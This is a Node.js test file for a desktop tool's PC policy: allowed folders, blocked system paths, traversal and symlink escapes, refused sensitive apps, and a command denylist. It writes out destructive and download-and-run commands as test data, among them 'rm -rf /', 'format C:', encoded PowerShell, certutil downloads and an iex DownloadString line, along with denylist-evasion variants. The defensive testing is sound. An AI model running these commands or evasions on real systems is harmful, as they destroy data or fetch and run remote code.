// DevDeck tests — PC policy (allowed folders, blocklist, commands).
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const policy = require('../src/pc-policy');

function tmpDir() {
  return fs.mkdtempSync(path.join(os.tmpdir(), 'devdeck-test-'));
}

test('policy: a path inside an allowed folder is allowed', () => {
  const dir = tmpDir();
  const res = policy.checkAllowed(path.join(dir, 'notes.txt'), { allowedFolders: [dir] });
  assert.equal(res.ok, true);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('policy: a path outside allowed folders is refused', () => {
  const dir = tmpDir();
  const res = policy.checkAllowed(path.join(os.tmpdir(), 'elsewhere.txt'), { allowedFolders: [dir] });
  assert.equal(res.ok, false);
  assert.match(res.error, /Outside your allowed folders/);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('policy: blocked system paths are refused even when allowed', () => {
  // Inject a Windows env explicitly: on a Linux CI runner SystemRoot
  // is unset, so the test must not depend on the host OS.
  const env = { SystemRoot: 'C:\\Windows', ProgramFiles: 'C:\\Program Files', 'ProgramFiles(x86)': 'C:\\Program Files (x86)', ProgramData: 'C:\\ProgramData' };
  const res = policy.checkAllowed('C:\\Windows\\System32\\evil.txt', { allowedFolders: ['C:\\Windows'], env });
  assert.equal(res.ok, false);
  assert.match(res.error, /Blocked path/);
  // The same path is also blocked without an allowed folder covering it.
  const res2 = policy.checkAllowed('C:\\Program Files\\x.txt', { allowedFolders: ['C:\\Users\\Test'], env });
  assert.equal(res2.ok, false);
});

test('policy: ".." traversal out of an allowed folder is refused', () => {
  const dir = tmpDir();
  const res = policy.checkAllowed(path.join(dir, '..', 'secret.txt'), { allowedFolders: [dir] });
  assert.equal(res.ok, false);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('policy: a symlink inside an allowed folder pointing outside is refused', () => {
  if (process.platform === 'win32') return; // symlink creation needs privileges on Windows
  const dir = tmpDir();
  const outside = tmpDir();
  const link = path.join(dir, 'link.txt');
  fs.writeFileSync(path.join(outside, 'secret.txt'), 'secret');
  try { fs.symlinkSync(path.join(outside, 'secret.txt'), link); } catch (_) { return; }
  const res = policy.checkAllowed(link, { allowedFolders: [dir] });
  assert.equal(res.ok, false, 'symlink escape must be refused, resolved to: ' + (res.resolved || ''));
  fs.rmSync(dir, { recursive: true, force: true });
  fs.rmSync(outside, { recursive: true, force: true });
});

test('policy: destructive commands are refused in every mode', () => {
  for (const cmd of ['format C:', 'shutdown /s', 'diskpart', 'rm -rf /', 'reg delete HKLM\\Software\\X', 'powershell -enc aGVsbG8=', 'certutil -urlcache http://x/y', 'schtasks /create /tn X']) {
    assert.ok(policy.refusedCommandReason(cmd), 'should refuse: ' + cmd);
  }
  assert.equal(policy.refusedCommandReason('dir'), null);
  assert.equal(policy.refusedCommandReason('echo hello'), null);
});

test('policy: network commands are detected', () => {
  assert.equal(policy.isNetworkCommand('curl https://example.com'), true);
  assert.equal(policy.isNetworkCommand('dir'), false);
});

test('policy: category mapping — deny overrides allow', () => {
  // The rule itself: categoryForAction must map write/delete/run to
  // the categories the main process enforces 'deny' on.
  assert.equal(policy.categoryForAction('write-file'), 'edit');
  assert.equal(policy.categoryForAction('delete-path'), 'edit');
  assert.equal(policy.categoryForAction('run-command'), 'run');
  assert.equal(policy.categoryForAction('read-file'), 'read');
  assert.equal(policy.categoryForAction('open-app'), 'appControl');
});

test('policy: sensitive apps are never resolved', () => {
  for (const app of ['chase', '1password', 'bitwarden', 'my bank app', 'health-app']) {
    const res = policy.resolveApp(app);
    assert.equal(res.ok, false, app + ' must be refused');
  }
  const ok = policy.resolveApp('notepad');
  assert.equal(ok.ok, true);
  assert.equal(ok.exe, 'notepad.exe');
  assert.equal(policy.resolveApp('unknown-app-xyz').ok, false);
});

// --- v1.8.0: denylist normalisation (audit S4) --------------------------

test('policy 1.8: double spaces do not dodge the denylist (reg  delete)', () => {
  assert.ok(policy.refusedCommandReason('reg  delete HKCU\\Software\\Test /f'));
  assert.ok(policy.refusedCommandReason('reg   add HKCU\\Software\\Test /v x'));
});

test('policy 1.8: caret escaping does not dodge the denylist (reg^ delete)', () => {
  assert.ok(policy.refusedCommandReason('reg^ delete HKCU\\Software\\Test /f'));
  assert.ok(policy.refusedCommandReason('reg ^delete HKCU\\Software\\Test /f'));
});

test('policy 1.8: PowerShell short flags do not dodge the denylist', () => {
  assert.ok(policy.refusedCommandReason('powershell -e SQBmACAAcwB0AHUAYwBrAA=='));
  assert.ok(policy.refusedCommandReason('powershell -enc SQBmACAAcwB0AHUAYwBrAA=='));
  assert.ok(policy.refusedCommandReason('pwsh -enc SQBmACAAcwB0AHUAYwBrAA=='));
  assert.ok(policy.refusedCommandReason('pwsh -e SQBmACAAcwB0AHUAYwBrAA=='));
  assert.ok(policy.refusedCommandReason('powershell.exe -encodedcommand SQBmACAAcwB0AHUAYwBrAA=='));
});

test('policy 1.8: iex as a standalone token is refused, even at the end', () => {
  assert.ok(policy.refusedCommandReason('iex (New-Object Net.WebClient).DownloadString("http://x")'));
  assert.ok(policy.refusedCommandReason('echo hi | iex'));
});

test('policy 1.8: harmless commands still pass the denylist', () => {
  assert.equal(policy.refusedCommandReason('dir C:\\Users'), null);
  assert.equal(policy.refusedCommandReason('npm test'), null);
  assert.equal(policy.refusedCommandReason('git status'), null);
  // -echo is not -EncodedCommand and must not be expanded into a refusal.
  assert.equal(policy.refusedCommandReason('powershell -echo hello'), null);
});

test('policy 1.8: normalizeCommand is exported and stable', () => {
  assert.equal(policy.normalizeCommand('reg  delete'), 'reg delete');
  assert.equal(policy.normalizeCommand('pwsh -enc x'), 'powershell -encodedcommand x');
});

// --- v1.8.0: executable paths (audit B1) ---------------------------------

test('policy 1.8: executable extensions are recognised (any case)', () => {
  for (const ext of ['.exe', '.msi', '.bat', '.cmd', '.ps1', '.vbs', '.lnk', '.scr', '.com']) {
    assert.equal(policy.isExecutablePath('C:\\Users\\x\\Desktop\\evil' + ext), true, ext);
    assert.equal(policy.isExecutablePath('C:\\Users\\x\\Desktop\\evil' + ext.toUpperCase()), true, ext + ' upper');
  }
  assert.equal(policy.isExecutablePath('C:\\Users\\x\\Desktop\\notes.txt'), false);
  assert.equal(policy.isExecutablePath('C:\\Users\\x\\Desktop\\folder'), false);
  assert.equal(policy.isExecutablePath('C:\\Users\\x\\Desktop\\report.pdf'), false);
});
